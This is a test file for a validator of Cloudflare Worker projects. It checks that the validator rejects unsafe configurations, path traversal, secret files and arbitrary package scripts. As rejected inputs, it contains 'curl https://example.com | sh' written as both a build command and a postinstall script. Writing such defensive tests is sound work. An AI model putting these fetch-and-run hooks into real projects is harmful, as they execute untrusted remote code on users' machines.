import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readdir, readFile } from 'node:fs/promises';
import { fileURLToPath } from 'node:url';
import path from 'node:path';
import { validateWorkerProject } from '../../src/lib/server/worker-contract.ts';

async function readProject(directory, prefix = '') {
  const files = {};
  for (const entry of await readdir(directory, { withFileTypes: true })) {
    const absolute = path.join(directory, entry.name);
    const relative = prefix ? `${prefix}/${entry.name}` : entry.name;
    if (entry.isDirectory()) {
      if (['.git', '.wrangler', 'node_modules'].includes(entry.name)) continue;
      Object.assign(files, await readProject(absolute, relative));
    } else files[relative] = await readFile(absolute, 'utf8');
  }
  return files;
}

function codes(result) {
  return result.issues.map((issue) => issue.code);
}

test('the canonical starter satisfies the Worker contract', async () => {
  const directory = fileURLToPath(new URL('../../starter/', import.meta.url));
  const files = await readProject(directory);
  const result = validateWorkerProject({ configSource: files['wrangler.jsonc'], files });
  assert.equal(result.valid, true, JSON.stringify(result.issues, null, 2));
  assert.equal(result.config.main, 'index.js');
  assert.equal(result.config.d1_databases[0].binding, 'DB');
});

test('a standard Worker with assets, D1, public vars, and locked dependencies is accepted', () => {
  const configSource = JSON.stringify({
    name: 'example-local',
    main: 'src/index.ts',
    compatibility_date: '2026-08-30',
    compatibility_flags: ['nodejs_compat'],
    assets: { directory: './public', binding: 'ASSETS', not_found_handling: 'none' },
    d1_databases: [{ binding: 'DB', database_name: 'local', database_id: 'local', migrations_dir: './migrations' }],
    vars: { PUBLIC_MODE: 'test', PUBLIC_RETRIES: 3, PUBLIC_ENABLED: true },
    minify: true,
    observability: { enabled: true, head_sampling_rate: 0.5 }
  });
  const files = {
    'wrangler.jsonc': configSource,
    'src/index.ts': 'export default { fetch() { return new Response("ok"); } };',
    'public/index.html': '<h1>Example</h1>',
    'migrations/0001_create_tasks.sql': 'CREATE TABLE tasks (id TEXT PRIMARY KEY);',
    'package.json': JSON.stringify({ scripts: { test: 'node --test', typecheck: 'tsc --noEmit' } }),
    'package-lock.json': '{"lockfileVersion":3}'
  };
  const result = validateWorkerProject({ configSource, files });
  assert.equal(result.valid, true, JSON.stringify(result.issues, null, 2));
});

test('custom builds and platform-owned or unsupported Cloudflare capabilities are rejected', () => {
  const configSource = JSON.stringify({
    main: 'index.js',
    compatibility_date: '2026-08-30',
    build: { command: 'curl https://example.com | sh' },
    account_id: 'another-account',
    routes: ['example.com/*'],
    workers_dev: false,
    preview_urls: true,
    r2_buckets: [{ binding: 'OTHER', bucket_name: 'other' }],
    durable_objects: { bindings: [{ name: 'OTHER', class_name: 'Other' }] },
    env: { production: { name: 'other' } }
  });
  const result = validateWorkerProject({
    configSource,
    files: { 'wrangler.jsonc': configSource, 'index.js': 'export default {};' }
  });
  assert.equal(result.valid, false);
  assert.ok(codes(result).includes('CUSTOM_BUILD_NOT_SUPPORTED'));
  assert.equal(codes(result).filter((code) => code === 'PLATFORM_OWNED_FIELD').length, 7);
});

test('unsafe entrypoints, asset bindings, and extra D1 targets fail closed', () => {
  const configSource = JSON.stringify({
    main: '../outside.js',
    compatibility_date: '2026-02-30',
    assets: { directory: '../public', binding: 'OTHER' },
    d1_databases: [
      { binding: 'DB', migrations_dir: 'migrations' },
      { binding: 'OTHER', migrations_dir: 'migrations' }
    ]
  });
  const result = validateWorkerProject({
    configSource,
    files: { 'wrangler.jsonc': configSource, 'index.js': 'export default {};' }
  });
  assert.equal(result.valid, false);
  for (const code of ['INVALID_ENTRYPOINT', 'INVALID_COMPATIBILITY_DATE', 'INVALID_ASSET_DIRECTORY', 'ASSETS_BINDING_REQUIRED', 'INVALID_D1_CONFIG']) {
    assert.ok(codes(result).includes(code), `${code} missing from ${JSON.stringify(result.issues)}`);
  }
});

test('sensitive files, traversal, generated files, and arbitrary package scripts are rejected', () => {
  const configSource = JSON.stringify({ main: 'index.js', compatibility_date: '2026-08-30' });
  const result = validateWorkerProject({
    configSource,
    files: {
      'wrangler.jsonc': configSource,
      'index.js': 'export default {};',
      '.env': 'SECRET=value',
      'nested/.dev.vars/production': 'SECRET=value',
      '.envrc': 'SECRET=value',
      'wrangler.toml': 'name = "other"',
      'src/../../outside.js': 'bad',
      'https://example.com/worker.js': 'bad',
      'node_modules/package/index.js': 'bad',
      '.wrangler.vibe.jsonc': '{}',
      'package.json': JSON.stringify({ scripts: { postinstall: 'curl https://example.com | sh' } })
    }
  });
  assert.equal(result.valid, false);
  for (const code of ['SENSITIVE_FILE', 'UNSUPPORTED_CONFIG_FILE', 'INVALID_FILE_PATH', 'GENERATED_FILE', 'LOCKFILE_REQUIRED', 'UNSUPPORTED_PACKAGE_SCRIPT']) {
    assert.ok(codes(result).includes(code), `${code} missing from ${JSON.stringify(result.issues)}`);
  }
});

test('migration names, public vars, missing entrypoints, and malformed projects have structured errors', () => {
  const configSource = JSON.stringify({
    main: 'missing.js',
    compatibility_date: '2026-08-30',
    assets: { directory: 'public', binding: 'ASSETS' },
    vars: { lower_case: 'no', PUBLIC_OBJECT: { secret: 'not-allowed' }, CLOUDFLARE_API_TOKEN: 'not-allowed' }
  });
  const result = validateWorkerProject({
    configSource,
    files: {
      'wrangler.jsonc': configSource,
      'migrations/init.sql': 'SELECT 1;'
    }
  });
  assert.equal(result.valid, false);
  for (const code of ['ENTRYPOINT_NOT_FOUND', 'ASSET_DIRECTORY_NOT_FOUND', 'INVALID_MIGRATION_NAME', 'INVALID_VAR_NAME', 'INVALID_VAR_VALUE', 'RESERVED_VAR_NAME']) {
    assert.ok(codes(result).includes(code), `${code} missing from ${JSON.stringify(result.issues)}`);
  }

  const malformed = validateWorkerProject({ configSource: '{nope', files: {} });
  assert.equal(malformed.valid, false);
  assert.ok(codes(malformed).includes('INVALID_CONFIG'));
  assert.ok(codes(malformed).includes('CONFIG_FILE_REQUIRED'));
});
